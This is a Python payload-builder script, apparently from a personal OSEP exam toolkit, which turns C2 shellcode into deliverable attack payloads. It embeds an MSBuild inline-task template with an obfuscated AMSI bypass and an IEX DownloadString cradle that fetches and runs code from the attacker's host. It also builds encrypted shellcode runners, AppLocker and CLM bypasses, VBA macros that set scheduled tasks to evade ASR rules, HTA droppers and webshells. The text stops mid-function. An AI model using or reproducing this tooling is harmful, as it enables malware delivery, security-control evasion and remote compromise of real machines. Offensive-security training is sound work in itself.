#!/usr/bin/env python3
"""build-all — interactive OSEP payload builder.

Drop /input/agent.bin → answer prompts → every exam payload is built,
patched with current IP/password, and ready in /output/. Designed for the
48-hour OSEP exam where AI assistance is unavailable.

Run inside the payload-shell container:
    cd ~/Desktop/AA-osep_toolkit_docker/docker && ./scripts/payload-shell.sh
    build-all
"""

from __future__ import annotations

import datetime as _dt
import ipaddress
import json
import os
import pathlib
import re
import secrets
import shutil
import subprocess
import sys
import textwrap
import traceback


# ─── Paths (relative to inside the payload-builder container) ──────────────
PAYLOADS_DIR = pathlib.Path("/payloads")
INPUT_DIR    = pathlib.Path("/input")
OUTPUT_DIR   = pathlib.Path("/output")
DELIVERY_DIR = OUTPUT_DIR
SHELLCODE    = INPUT_DIR / "agent.bin"
ENC_FILE     = INPUT_DIR / "agent.bin.aes.enc"
META_FILE    = INPUT_DIR / "agent.bin.aes.meta"
LOG_FILE     = OUTPUT_DIR / ".build-log.txt"
CONFIG_FILE  = OUTPUT_DIR / ".build-config.json"

TEMPLATES = {
    "1": ("Process Hollowing .exe",  PAYLOADS_DIR / "shellcode_runners/05_aes_process_hollowing.cs"),
    "2": ("Basic Runner .exe",       PAYLOADS_DIR / "shellcode_runners/06_aes_basic_runner.cs"),
    "3": ("AppLocker Bypass .csproj", PAYLOADS_DIR / "applocker_bypass/applocker_msbuild.csproj"),
    "4": ("CLM Bypass .csproj",      PAYLOADS_DIR / "powershell_runners/clm_bypass_msbuild.csproj"),
    "5": ("HTA Dropper .hta",        PAYLOADS_DIR / "hta_dropper/hta_dropper.hta"),
    "6": ("basic.aspx — URL one-shot ?cmd= shell (browser-friendly)",
          PAYLOADS_DIR / "webshells/basic.aspx"),
    "7": ("InstallUtil Bypass .cs",  PAYLOADS_DIR / "applocker_bypass/installutil_bypass.cs"),
    "8": ("vba_xor_download.vba — XOR download + inline shellcode (PROVEN WORKING)",
          PAYLOADS_DIR / "vba_macros/vba_xor_download.vba"),
    "9": ("interactive.aspx — p0wny-style AJAX terminal (browser-friendly)",
          PAYLOADS_DIR / "webshells/interactive.aspx"),
    "10": ("vba_schtask_runner.vba — Scheduled task COM persistence, ASR-proof (downloads + runs .exe independently of Word)",
           PAYLOADS_DIR / "vba_macros/vba_schtask_runner.vba"),
    "11": ("vba_schtask_msbuild.vba — Schtask + MSBuild, AppLocker+CLM bypass (downloads .csproj, no PowerShell needed)",
           PAYLOADS_DIR / "vba_macros/vba_schtask_msbuild.vba"),
    "12": ("p0wny.php — interactive PHP webshell (browser-friendly)",
           PAYLOADS_DIR / "webshells/p0wny_shell.php"),
}
CRADLE_TEMPLATE = PAYLOADS_DIR / "powershell_runners/ps_runner_cradle.ps1"


# ─── Colours ───────────────────────────────────────────────────────────────
class C:
    G = "\033[32m"; R = "\033[31m"; Y = "\033[33m"
    BC = "\033[36m"; B = "\033[1m"; X = "\033[0m"

def cprint(colour: str, msg: str) -> None:
    print(f"{colour}{msg}{C.X}")

def info(msg):  cprint(C.BC, f"[*] {msg}")
def ok(msg):    cprint(C.G,  f"[+] {msg}")
def warn(msg):  cprint(C.Y,  f"[!] {msg}")
def err(msg):   cprint(C.R,  f"[-] {msg}")


# ─── Misc helpers ──────────────────────────────────────────────────────────
def banner() -> None:
    print()
    cprint(C.BC + C.B, "=" * 64)
    cprint(C.BC + C.B, "   OSEP PAYLOAD BUILDER v1.0")
    cprint(C.BC + C.B, "   Drop agent.bin -> answer prompts -> all payloads ready")
    cprint(C.BC + C.B, "=" * 64)
    print()

def ask(prompt: str, default: str | None = None) -> str:
    """Ask the user a question, return their answer (stripped). Empty → default."""
    suffix = f" [{default}]" if default else ""
    try:
        ans = input(f"{C.Y}{prompt}{suffix}: {C.X}").strip()
    except EOFError:
        return default or ""
    return ans or (default or "")

def ask_yn(prompt: str, default: str = "Y") -> bool:
    suffix = "[Y/n]" if default.upper() == "Y" else "[y/N]"
    while True:
        ans = ask(f"{prompt} {suffix}", default).strip().lower()
        if ans in ("y", "yes"):  return True
        if ans in ("n", "no"):   return False

def valid_ipv4(addr: str) -> bool:
    try:
        ipaddress.IPv4Address(addr); return True
    except (ipaddress.AddressValueError, ValueError):
        return False


# ─── Screen 1: shellcode check ─────────────────────────────────────────────
def check_shellcode() -> int:
    """Return shellcode size in bytes, or exit if missing/empty/sus."""
    info("Checking for shellcode...")
    if not SHELLCODE.exists():
        warn(f"No shellcode found at {SHELLCODE}")
        warn("")
        warn("How to generate:")
        warn("  1. Adaptix GUI -> Agents -> Generate Agent")
        warn("  2. Listener: your HTTP listener")
        warn("  3. Format: Shellcode (Raw), Arch: x64")
        warn("  4. Save as agent.bin")
        warn("  5. Move to: ~/Desktop/AA-osep_toolkit_docker/docker/payload-input/agent.bin")
        warn("")
        warn("Then run build-all again.")
        sys.exit(1)
    size = SHELLCODE.stat().st_size
    if size == 0:
        err(f"{SHELLCODE} is 0 bytes — regenerate in Adaptix")
        sys.exit(1)
    ok(f"Found: {SHELLCODE} ({size} bytes)")
    if size < 1000 or size > 10_000_000:
        warn(f"agent.bin is {size} bytes — that's outside the typical 1KB–10MB range.")
        if not ask_yn("Continue anyway?", "N"):
            sys.exit(0)
    return size


# ─── Screen 2: IP detection / selection ────────────────────────────────────
def detect_ips() -> list[tuple[str, str]]:
    """Return [(iface, ip), ...] sorted with tun* first (likely the VPN)."""
    # Prefer host-supplied list (set by payload-shell.sh) when available.
    env = os.environ.get("HOST_IPS", "").strip()
    pairs: list[tuple[str, str]] = []
    if env:
        for piece in env.split(","):
            if "=" in piece:
                iface, ip = piece.split("=", 1)
                if valid_ipv4(ip):
                    pairs.append((iface.strip(), ip.strip()))
    if not pairs:
        # Fallback: ask the kernel directly. Inside a non-host-net container
        # this returns only the docker bridge — not super useful, but better
        # than nothing.
        try:
            r = subprocess.run(["ip", "-o", "-4", "addr", "show"],
                               capture_output=True, text=True, check=False)
            for line in r.stdout.splitlines():
                # Format: "N: iface    inet 10.0.0.5/24 brd ..."
                parts = line.split()
                if len(parts) < 4 or parts[2] != "inet":
                    continue
                iface = parts[1]
                ip = parts[3].split("/", 1)[0]
                if iface == "lo" or not valid_ipv4(ip):
                    continue
                pairs.append((iface, ip))
        except FileNotFoundError:
            pass

    def sort_key(t: tuple[str, str]) -> tuple[int, str]:
        iface = t[0]
        # tun* (VPN) → 0, eth*/ens* → 1, everything else → 2
        if iface.startswith("tun"): return (0, iface)
        if iface.startswith(("eth", "ens", "enp", "wlan", "wlp")): return (1, iface)
        return (2, iface)
    pairs.sort(key=sort_key)
    return pairs

def select_ip() -> str:
    info("Detecting network interfaces...")
    pairs = detect_ips()

    if not pairs:
        warn("No interfaces detected (container has no host networking and "
             "HOST_IPS was not passed in).")
        env_ip = os.environ.get("KALI_IP", "").strip()
        if env_ip and valid_ipv4(env_ip):
            info(f"KALI_IP from environment: {env_ip}")
            pairs = [("env", env_ip)]

    while True:
        if pairs:
            print()
            print("    Detected interfaces:")
            for i, (iface, ip) in enumerate(pairs, 1):
                tag = "  (VPN)" if iface.startswith("tun") else ""
                print(f"      {i}) {iface:8s} {ip}{tag}")
            print(f"      m)  enter a custom IP")
            print()
            default = "1"
            ans = ask(
                f"Pick interface [1-{len(pairs)}] or type an IP",
                default,
            ).strip()
        else:
            ans = ask("Enter Kali IP").strip()

        # Numeric selection from the list.
        if ans.isdigit() and pairs:
            idx = int(ans)
            if 1 <= idx <= len(pairs):
                iface, ip = pairs[idx - 1]
                ok(f"Selected {iface}: {ip}")
                return ip
            err(f"Pick a number between 1 and {len(pairs)}.")
            continue

        # Manual-entry trigger.
        if ans.lower() in ("m", "c", "custom", "manual"):
            while True:
                manual = ask("Enter Kali IP").strip()
                if valid_ipv4(manual):
                    ok(f"Using custom IP: {manual}")
                    return manual
                err(f"Invalid IPv4 address: {manual!r}")

        # User typed an IP directly.
        if valid_ipv4(ans):
            ok(f"Using IP: {ans}")
            return ans

        err(f"Not a valid choice or IPv4 address: {ans!r}")


# ─── Screen 3 & 4: HTTP port and AES password ──────────────────────────────
def select_http_port() -> int:
    print()
    while True:
        ans = ask("HTTP server port for file hosting / cradle delivery", "80")
        try:
            port = int(ans)
            if 1 <= port <= 65535:
                return port
        except ValueError:
            pass
        err("Port must be a number between 1 and 65535.")

def select_password() -> str:
    ans = ask("AES password (Enter for random, or type one)", "")
    if not ans:
        ans = secrets.token_urlsafe(16)
        ok(f"Generated password: {ans}")
        warn("WRITE THIS DOWN — you need it if you debug decryption issues.")
    else:
        ok(f"Using password: {ans}")
    return ans


# ─── Screen 5: payload selection ───────────────────────────────────────────
def select_payloads() -> list[str]:
    print()
    print("Which payloads to build?\n")
    print(f"  [{C.B}A{C.X}] ALL — build everything (recommended for fresh exam start)")
    print("  " + "─" * 52)
    for k, (name, _) in TEMPLATES.items():
        print(f"  [{k}] {name}")
    print("  " + "─" * 52)
    print(f"  [{C.B}C{C.X}] Cradle-only — patch IPs in cradle + delivery files only")
    print("       (use when you already have .exe but changed networks)\n")
    while True:
        ans = ask("Choice", "A").strip().upper()
        if ans == "A":
            return list(TEMPLATES.keys())
        if ans == "C":
            return ["C"]
        # Comma-separated list of digits
        parts = [p.strip() for p in ans.split(",") if p.strip()]
        if all(p in TEMPLATES for p in parts) and parts:
            return parts
        err(f"Invalid choice: {ans!r}. Use A, C, single number, or comma list (e.g. 1,3,5).")


# ─── Encoder runner — done once per build ──────────────────────────────────
class EncodedShellcode:
    """All four AES fields parsed from the encoder output, plus raw bytes."""
    def __init__(self, password, salt_bytes, iv_bytes, encrypted_bytes,
                 cs_salt, cs_iv, cs_enc_size, cs_enc_bytes, iterations):
        self.password = password
        self.salt = salt_bytes
        self.iv = iv_bytes
        self.encrypted = encrypted_bytes
        self.cs_salt = cs_salt          # text fragment "0x12,0x34,..." for .cs templates
        self.cs_iv = cs_iv
        self.cs_enc_size = cs_enc_size  # int — encrypted byte count
        self.cs_enc_bytes = cs_enc_bytes
        self.iterations = iterations

def run_encoder(password: str) -> EncodedShellcode:
    info(f"Encoding shellcode (AES-256-CBC, password: {password})...")
    r = subprocess.run(
        ["encode-shellcode", "aes", str(SHELLCODE), password],
        capture_output=True, text=True
    )
    if r.returncode != 0:
        err("encode-shellcode failed:")
        print(r.stderr or r.stdout)
        if "command not found" in (r.stderr or "").lower():
            err("Are you inside the payload-shell container?")
            err("Run: cd ~/Desktop/AA-osep_toolkit_docker/docker && ./scripts/payload-shell.sh")
        sys.exit(1)
    out = r.stdout

    # Parse the C# arrays from stdout
    m_salt = re.search(r'aesSalt\s*=\s*new byte\[\d+\]\s*\{([^}]+)\}', out, re.DOTALL)
    m_iv   = re.search(r'aesIV\s*=\s*new byte\[\d+\]\s*\{([^}]+)\}',   out, re.DOTALL)
    m_enc  = re.search(r'encryptedShellcode\s*=\s*new byte\[(\d+)\]\s*\{([^}]+)\}', out, re.DOTALL)
    m_iter = re.search(r'aesIterations\s*=\s*(\d+)\s*;', out)
    if not (m_salt and m_iv and m_enc):
        err("Could not parse encoder output (encode-shellcode format may have changed).")
        print(out[-2000:])
        sys.exit(1)

    cs_salt = m_salt.group(1).strip()
    cs_iv = m_iv.group(1).strip()
    cs_enc_size = int(m_enc.group(1))
    cs_enc_bytes = m_enc.group(2).strip()
    iterations = int(m_iter.group(1)) if m_iter else 100000

    # Read raw bytes from the encoder's saved files (used by delivery files).
    # encode-shellcode wrapper passes -s flag, so these always exist after a run.
    if not ENC_FILE.exists() or not META_FILE.exists():
        err("Encoder did not save delivery files (no .aes.enc / .aes.meta in /input).")
        sys.exit(1)
    blob = ENC_FILE.read_bytes()
    salt_bytes = blob[:16]
    iv_bytes = blob[16:32]
    encrypted_bytes = blob[32:]

    ok(f"Encoded: {len(encrypted_bytes)} bytes "
       f"(salt: {salt_bytes.hex()[:16]}..., iv: {iv_bytes.hex()[:16]}...)")
    return EncodedShellcode(password, salt_bytes, iv_bytes, encrypted_bytes,
                            cs_salt, cs_iv, cs_enc_size, cs_enc_bytes, iterations)


# ─── Per-payload builders ──────────────────────────────────────────────────
def build_cs_runner(template: pathlib.Path, enc: EncodedShellcode,
                    output_name: str) -> tuple[bool, str]:
    """Patch a .cs runner with AES fields and compile it. Returns (ok, message)."""
    if not template.exists():
        return False, f"template not found: {template}"
    src = template.read_text()
    # Reuse the proven build-aes regex set (also handles `readonly` modifier).
    src = re.sub(
        r'(private\s+static\s+(?:readonly\s+)?string\s+aesPassword\s*=\s*)"[^"]*"\s*;',
        rf'\1"{enc.password}";', src,
    )
    src = re.sub(
        r'(private\s+static\s+(?:readonly\s+)?byte\[\]\s+aesSalt\s*=\s*new\s+byte\[)\d+(\]\s*\{)[^}]+(\})',
        rf'\g<1>16\g<2>\n    {enc.cs_salt}\n\g<3>', src, flags=re.DOTALL,
    )
    src = re.sub(
        r'(private\s+static\s+(?:readonly\s+)?byte\[\]\s+aesIV\s*=\s*new\s+byte\[)\d+(\]\s*\{)[^}]+(\})',
        rf'\g<1>16\g<2>\n    {enc.cs_iv}\n\g<3>', src, flags=re.DOTALL,
    )
    src = re.sub(
        r'(private\s+static\s+(?:readonly\s+)?byte\[\]\s+encryptedShellcode\s*=\s*new\s+byte\[)\d+(\]\s*\{)[^}]+(\})',
        rf'\g<1>{enc.cs_enc_size}\g<2>\n    {enc.cs_enc_bytes}\n\g<3>',
        src, flags=re.DOTALL,
    )

    if 'aesPassword = "' + enc.password not in src:
        return False, "regex did not match aesPassword field — template may have changed"

    build_dir = pathlib.Path("/tmp/build"); build_dir.mkdir(exist_ok=True)
    patched = build_dir / template.name
    patched.write_text(src)

    r = subprocess.run(["compile-cs", str(patched)], capture_output=True, text=True)
    if r.returncode != 0:
        return False, f"compile-cs failed: {r.stderr.strip() or r.stdout.strip()[-300:]}"

    # compile-cs writes /output/<basename>.exe. Rename if requested.
    default_out = OUTPUT_DIR / (template.stem + ".exe")
    target = OUTPUT_DIR / output_name
    if default_out.resolve() != target.resolve():
        shutil.move(default_out, target)
    return True, f"{target.name} ({target.stat().st_size} bytes)"


_CLEAN_CRADLE_CSPROJ_TEMPLATE = '''<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Build">
    <__TASK__ />
  </Target>
  <UsingTask TaskName="__TASK__" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Reference Include="System.Management.Automation" />
      <Code Type="Class" Language="cs">
<![CDATA[
using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using Microsoft.Build.Framework;
using Microsoft.Build.Utilities;

public class __TASK__ : Task
{
    public override bool Execute()
    {
        try
        {
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();

            string a1 = "$t=[Ref].Assembly.GetTypes()|";
            string a2 = "%{if($_.Name -like ('*iU' + 't*')){$_}};";
            string a3 = "$f=$t.GetFields('NonPublic,Static')|";
            string a4 = "?{$_.Name -like ('*Cont' + 'ext')};";
            string a5 = "$f.SetValue($null,[IntPtr]::Zero)";

            PowerShell p1 = PowerShell.Create();
            p1.Runspace = rs;
            p1.AddScript(a1 + a2 + a3 + a4 + a5);
            p1.Invoke();
            p1.Dispose();

            string h = "__IP__";
            string u = "http://" + h + ":__PORT__/ps_runner_cradle.ps1";
            string c1 = "I" + "EX((New-Object Net.";
            string c2 = "WebCli" + "ent).Download" + "String('";
            string c3 = "'))";

            PowerShell p2 = PowerShell.Create();
            p2.Runspace = rs;
            p2.AddScript(c1 + c2 + u + c3);
            p2.Invoke();
            p2.Dispose();

            rs.Close();
        }
        catch { }
        return true;
    }
}
]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
'''


def _render_clean_cradle(task_name: str, ip: str, port: int) -> str:
    """Substitute the three placeholders into the clean-cradle template.

    Plain string-replace (not f-string / .format) avoids brace-doubling pain
    in the embedded PowerShell ScriptBlocks ('%{...}', '?{...}').
    """
    return (_CLEAN_CRADLE_CSPROJ_TEMPLATE
            .replace("__TASK__", task_name)
            .replace("__IP__", ip)
            .replace("__PORT__", str(port)))


_CLEAN_CRADLE_MAX_BYTES = 5 * 1024  # safety ceiling per the build spec


def build_applocker_cradle_csproj(ip: str, port: int) -> tuple[bool, str]:
    """Write a clean cradle-only MSBuild .csproj for the AppLocker bypass.

    No P/Invoke, no byte arrays, no shellcode. Under 5 KB. The encrypted
    shellcode is downloaded at runtime from delivery/encrypted.bin via the
    cradle, NOT embedded here (that's what was getting AMSI-flagged).
    """
    out = OUTPUT_DIR / "applocker_msbuild.csproj"
    out.write_text(_render_clean_cradle("AppLockerCradleTask", ip, port))
    sz = out.stat().st_size
    if sz > _CLEAN_CRADLE_MAX_BYTES:
        return False, f"generated {sz} bytes (over {_CLEAN_CRADLE_MAX_BYTES}-byte ceiling)"
    return True, f"{out.name} (CLEAN cradle, {sz} bytes)"


def build_applocker_shellcode_csproj(template: pathlib.Path, enc: EncodedShellcode,
                                     ip: str, port: int) -> tuple[bool, str]:
    """Generate a SHELLCODE-mode applocker_msbuild.csproj from the source
    template. Embeds the AES-encrypted shellcode directly (no HTTP fetch at
    runtime, no PowerShell). Also makes the AssemblyFile path universal so
    32-bit MSBuild works as a fallback, and strips the unused SMA reference.
    """
    if not template.exists():
        return False, f"template not found: {template}"
    src = template.read_text()

    # 1. LHOST / LPORT / PAYLOAD_MODE
    src = re.sub(r'(const\s+string\s+LHOST\s*=\s*)"[^"]*"', rf'\1"{ip}"', src)
    src = re.sub(r'(const\s+string\s+LPORT\s*=\s*)"[^"]*"', rf'\1"{port}"', src)
    src = re.sub(r'(const\s+string\s+PAYLOAD_MODE\s*=\s*)"[^"]*"',
                 r'\1"shellcode"', src)

    # 2. ModeShellcode() AES fields — short names: pw / iter / salt / iv / enc
    src = re.sub(r'(string\s+pw\s*=\s*)"[^"]*"\s*;',
                 rf'\1"{enc.password}";', src)
    src = re.sub(r'(int\s+iter\s*=\s*)\d+\s*;',
                 rf'\g<1>{enc.iterations};', src)
    src = re.sub(
        r'(byte\[\]\s+salt\s*=\s*new\s+byte\[\]\s*\{)[^}]*(\})',
        rf'\g<1> {enc.cs_salt} \g<2>', src, flags=re.S,
    )
    src = re.sub(
        r'(byte\[\]\s+iv\s*=\s*new\s+byte\[\]\s*\{)[^}]*(\})',
        rf'\g<1> {enc.cs_iv} \g<2>', src, flags=re.S,
    )
    # `enc` declaration carries an inline `// REPLACE` comment in the source
    # — replace the whole line up to the comment so we don't leave dangling text.
    src = re.sub(
        r'byte\[\]\s+enc\s*=\s*new\s+byte\[\]\s*\{[^}]*\}\s*;[^\n]*',
        f'byte[] enc  = new byte[{enc.cs_enc_size}] {{\n    {enc.cs_enc_bytes}\n        }};',
        src, flags=re.S,
    )

    # 3. AssemblyFile → universal path so 32-bit MSBuild works as a fallback
    src = re.sub(
        r'AssemblyFile="[^"]*Microsoft\.Build\.Tasks\.v4\.0\.dll"',
        r'AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.v4.0.dll"',
        src,
    )

    # 4. Stub ModeCradle() — its body references System.Management.Automation
    # inline, so even though shellcode mode never calls it, removing the SMA
    # reference would break compilation. Delegate to ModeShellcode() instead so
    # the cradle/default switch cases still work and no SMA symbols remain.
    src = re.sub(
        r'void\s+ModeCradle\s*\(\s*\).*?(?=//\s*={5,})',
        'void ModeCradle() { ModeShellcode(); }\n\n    ',
        src, flags=re.S,
    )

    # 5. Drop the SMA reference — no longer needed once ModeCradle is stubbed.
    src = re.sub(
        r'^[ \t]*<Reference\s+Include="System\.Management\.Automation"\s*/>\s*\n',
        '', src, flags=re.MULTILINE,
    )

    # Sanity checks
    if 'PAYLOAD_MODE = "shellcode"' not in src:
        return False, "PAYLOAD_MODE patch failed"
    if f'LHOST = "{ip}"' not in src:
        return False, "LHOST patch failed"
    if f'pw = "{enc.password}"' not in src:
        return False, "pw patch failed"
    if "$(MSBuildToolsPath)" not in src:
        return False, "AssemblyFile patch failed"
    if re.search(r'<Reference\s+Include="System\.Management\.Automation"', src):
        return False, "<Reference> for SMA still present"
    if "System.Management.Automation" in src:
        return False, "SMA namespace reference still in C# body"

    out = OUTPUT_DIR / "applocker_msbuild.csproj"
    out.write_text(src)
    return True, (f"{out.name} (SHELLCODE mode, {enc.cs_enc_size}-byte payload "
                  f"embedded, {out.stat().st_size} bytes total)")


def build_clm_cradle_csproj(ip: str, port: int) -> tuple[bool, str]:
    """Same minimal cradle template as the AppLocker version. The fresh
    Runspace inherits FullLanguage by default, which is what bypasses CLM.
    Differs only in the C# class name so beacon logs distinguish the two.
    """
    out = OUTPUT_DIR / "clm_bypass_msbuild.csproj"
    out.write_text(_render_clean_cradle("CLMBypassTask", ip, port))
    sz = out.stat().st_size
    if sz > _CLEAN_CRADLE_MAX_BYTES:
        return False, f"generated {sz} bytes (over {_CLEAN_CRADLE_MAX_BYTES}-byte ceiling)"
    return True, f"{out.name} (CLEAN cradle, {sz} bytes)"


# ─── VBA XOR download (proven working — AES via .NET COM fails on targets) ─
# RijndaelManaged via CreateObject() does not work in VBA on the challenge
# machines, so we XOR-encode the shellcode with a single random byte. The VBA
# downloads sc.xor over HTTP, XORs it back inline, then executes it.
def build_vba_xor_download(template: pathlib.Path,
                           ip: str, port: int) -> tuple[bool, str]:
    """Encode agent.bin with a random 1-byte XOR key -> delivery/sc.xor,
    patch vba_xor_download.vba with URL + XOR key."""
    if not template.exists():
        return False, f"template not found: {template}"
    if not SHELLCODE.exists():
        return False, f"agent.bin missing at {SHELLCODE}"

    plaintext = SHELLCODE.read_bytes()
    # Random byte 0x01..0xFF — never 0x00 (would be a no-op).
    key = secrets.randbelow(255) + 1
    encoded = bytes(b ^ key for b in plaintext)

    DELIVERY_DIR.mkdir(parents=True, exist_ok=True)
    blob_path = DELIVERY_DIR / "sc.xor"
    blob_path.write_bytes(encoded)

    url = f"http://{ip}:{port}/sc.xor"
    src = template.read_text()
    src = src.replace("PLACEHOLDER_URL", url)
    src = src.replace("PLACEHOLDER_XOR_KEY", f"&H{key:02X}")

    if "PLACEHOLDER_URL" in src:
        return False, "PLACEHOLDER_URL not replaced"
    if "PLACEHOLDER_XOR_KEY" in src:
        return False, "PLACEHOLDER_XOR_KEY not replaced"
    if url not in src:
        return False, "URL not present after patch"

    out = DELIVERY_DIR / "vba_xor_download.vba"
    out.write_text(src)
    return True, (f"{out.name} ({out.stat().st_size} bytes); "
                  f"sc.xor ({len(encoded)} bytes); "
                  f"XOR key: &H{key:02X}; URL: {url}")


# ─── VBA scheduled-task runner (ASR-proof: task runs under svchost.exe) ────
# Schedule.Service COM creates a Windows scheduled task 5 s after Word opens.
# Because the task runs under svchost.exe — not Office — ASR child-process
# rules don't fire and the beacon survives even if Word is killed instantly.
def build_vba_schtask_runner(template: pathlib.Path,
                             ip: str, port: int) -> tuple[bool, str]:
    """Patch vba_schtask_runner.vba with LHOST / LPORT / EXE_FILENAME and
    write it to /output/. EXE filename is hardcoded — edit the output VBA
    if a different filename is required."""
    if not template.exists():
        return False, f"template not found: {template}"

    exe_filename = "05_aes_process_hollowing.exe"
    if not (OUTPUT_DIR / exe_filename).exists():
        warn(f"{exe_filename} is not in /output/ yet — build it (option 1 or 2) "
             f"or drop it there before starting the HTTP server.")

    src = template.read_text()
    src = src.replace("LHOST", ip)
    src = src.replace("LPORT", str(port))
    src = src.replace("EXE_FILENAME", exe_filename)

    expected_url = f"http://{ip}:{port}/{exe_filename}"
    if expected_url not in src:
        return False, f"URL not present after patch (expected: {expected_url})"

    DELIVERY_DIR.mkdir(parents=True, exist_ok=True)
    out = DELIVERY_DIR / "vba_schtask_runner.vba"
    out.write_text(src)

    # Print the patched VBA so the user can copy-paste straight into
    # Build DOCM.bat (Alt+F11 → ThisDocument).
    print()
    cprint(C.BC + C.B, "--- BEGIN vba_schtask_runner.vba (copy-paste into Word) ---")
    print(src)
    cprint(C.BC + C.B, "--- END vba_schtask_runner.vba ---")
    print()
    warn("Save as .doc (Word 97-2003), NOT .docm")
    print()

    return True, (f"{out.name} ({out.stat().st_size} bytes); "
                  f"EXE: {exe_filename}; URL: {expected_url}")


# ─── VBA schtask + MSBuild (AppLocker + CLM bypass, no PowerShell on disk) ─
# Macro downloads a .csproj over HTTP via MSXML2 COM (not PowerShell, not URL
# moniker) and writes it to C:\Windows\Tasks\update.csproj. A scheduled task
# fires 5s later and runs MSBuild against the .csproj — MSBuild is a signed
# LOLBin so AppLocker allows it; the inline-task code path bypasses CLM by
# spinning up a fresh FullLanguage runspace. No .exe on disk, no powershell.exe
# in the process tree.
def build_vba_schtask_msbuild(template: pathlib.Path,
                              ip: str, port: int) -> tuple[bool, str]:
    """Patch vba_schtask_msbuild.vba with LHOST / LPORT / CSPROJ_FILENAME and
    write it to /output/. .csproj filename is hardcoded — edit the output
    VBA if a different filename is required."""
    if not template.exists():
        return False, f"template not found: {template}"

    csproj_filename = "applocker_msbuild.csproj"
    if not (OUTPUT_DIR / csproj_filename).exists():
        warn(f"{csproj_filename} is not in /output/ yet — build it (option 3 or 4) "
             f"or drop it there before starting the HTTP server.")

    src = template.read_text()
    src = src.replace("LHOST", ip)
    src = src.replace("LPORT", str(port))
    src = src.replace("CSPROJ_FILENAME", csproj_filename)

    expected_url = f"http://{ip}:{port}/{csproj_filename}"
    if expected_url not in src:
        return False, f"URL not present after patch (expected: {expected_url})"

    DELIVERY_DIR.mkdir(parents=True, exist_ok=True)
    out = DELIVERY_DIR / "vba_schtask_msbuild.vba"
    out.write_text(src)

    # Print the patched VBA so the user can copy-paste straight into
    # Build DOCM.bat (Alt+F11 → ThisDocument).
    print()
    cprint(C.BC + C.B, "--- BEGIN vba_schtask_msbuild.vba (copy-paste into Word) ---")
    print(src)
    cprint(C.BC + C.B, "--- END vba_schtask_msbuild.vba ---")
    print()
    warn("Save as .doc (Word 97-2003), NOT .docm")
    print()

    return True, (f"{out.name} ({out.stat().st_size} bytes); "
                  f"CSPROJ: {csproj_filename}; URL: {expected_url}")


def patch_cradle(template: pathlib.Path, ip: str, port: int,
                 dest: pathlib.Path) -> tuple[bool, str]:
    if not template.exists():
        return False, f"cradle template not found: {template}"
    src = template.read_text()
    src = re.sub(r'(\$LHOST\s*=\s*)"[^"]*"', rf'\1"{ip}"', src)
    src = re.sub(r'(\$LPORT\s*=\s*)"[^"]*"', rf'\1"{port}"', src)
    if f'$LHOST = "{ip}"' not in src:
        return False, "regex did not match $LHOST — template may have changed"
    dest.parent.mkdir(parents=True, exist_ok=True)
    dest.write_text(src)
    return True, f"{dest.name} (PATCHED, IP: {ip}, port: {port})"


def _patch_yourip(src: str, ip: str, port: int) -> str:
    """Replace YOURIP and YOURPORT placeholders. Used by HTA + InstallUtil
    templates."""
    src = src.replace("YOURIP", ip)
    src = src.replace("YOURPORT", str(port))
    return src


def patch_hta(template: pathlib.Path, ip: str, port: int) -> tuple[bool, str]:
    if not template.exists():
        return False, f"template not found: {template}"
    src = _patch_yourip(template.read_text(), ip, port)
    if "YOURIP" in src:
        return False, "YOURIP placeholder still present after patching"
    out = OUTPUT_DIR / "hta_dropper.hta"
    out.write_text(src)
    return True, f"{out.name} (PATCHED, IP: {ip}, port: {port})"


def copy_webshell(template: pathlib.Path, out_name: str) -> tuple[bool, str]:
    """Standalone interactive webshell — verbatim copy, no patching."""
    if not template.exists():
        return False, f"template not found: {template}"
    out = OUTPUT_DIR / out_name
    shutil.copyfile(template, out)
    return True, f"{out.name} ({out.stat().st_size} bytes, verbatim copy)"


def patch_installutil(template: pathlib.Path, ip: str, port: int) -> tuple[bool, str]:
    """Patch IP/port and copy the .cs to /output/. Compilation needs
    System.Management.Automation.dll which isn't shipped with Mono on
    Ubuntu — leave it as source for the user to compile on a Windows host
    (csc.exe) or any box with the SMA reference available."""
    if not template.exists():
        return False, f"template not found: {template}"
    src = _patch_yourip(template.read_text(), ip, port)
    if "YOURIP" in src:
        return False, "YOURIP placeholder still present after patching"
    out = OUTPUT_DIR / "installutil_bypass.cs"
    out.write_text(src)
    return True, (f"{out.name} ({out.stat().st_size} bytes, source only — "
                  f"compile on target with csc.exe)")


def write_delivery_files(enc: EncodedShellcode) -> tuple[bool, str]:
    """Create encrypted.bin + keydata.txt for the cradle to download."""
    DELIVERY_DIR.mkdir(parents=True, exist_ok=True)
    enc_path = DELIVERY_DIR / "encrypted.bin"
    key_path = DELIVERY_DIR / "keydata.txt"
    enc_path.write_bytes(enc.encrypted)
    key_path.write_text(
        f"{enc.password}|{enc.iterations}|{enc.salt.hex()}|{enc.iv.hex()}"
    )
    return True, (f"encrypted.bin ({enc_path.stat().st_size} bytes), "
                  f"keydata.txt")


# ─── Output cleanup ────────────────────────────────────────────────────────
def maybe_clean_output() -> None:
    if not OUTPUT_DIR.exists():
        OUTPUT_DIR.mkdir(parents=True, exist_ok=True); return
    leftovers = [p for p in OUTPUT_DIR.iterdir() if not p.name.startswith(".")]
    if not leftovers:
        return
    info("Output directory has files from a previous build:")
    for p in sorted(leftovers)[:10]:
        print(f"    {p.name}")
    if len(leftovers) > 10:
        print(f"    ... and {len(leftovers) - 10} more")
    if ask_yn("Clean and rebuild?", "Y"):
        for p in leftovers:
            if p.is_dir(): shutil.rmtree(p)
            else: p.unlink()
        ok("Cleaned /output/")


# ─── Build dispatcher ──────────────────────────────────────────────────────
def run_build(selection: list[str], ip: str, port: int,
              password: str) -> dict[str, tuple[bool, str]]:
    """Execute every selected payload. Returns {label: (ok, msg)}."""
    results: dict[str, tuple[bool, str]] = {}
    cradle_only = selection == ["C"]

    # Encode once (skip if cradle-only and no delivery rebuild requested)
    enc: EncodedShellcode | None = None
    # Anything except an empty selection needs the encoder run: 1/2 embed
    # encrypted shellcode in the .exe; 3/4/5 deliver the same encrypted
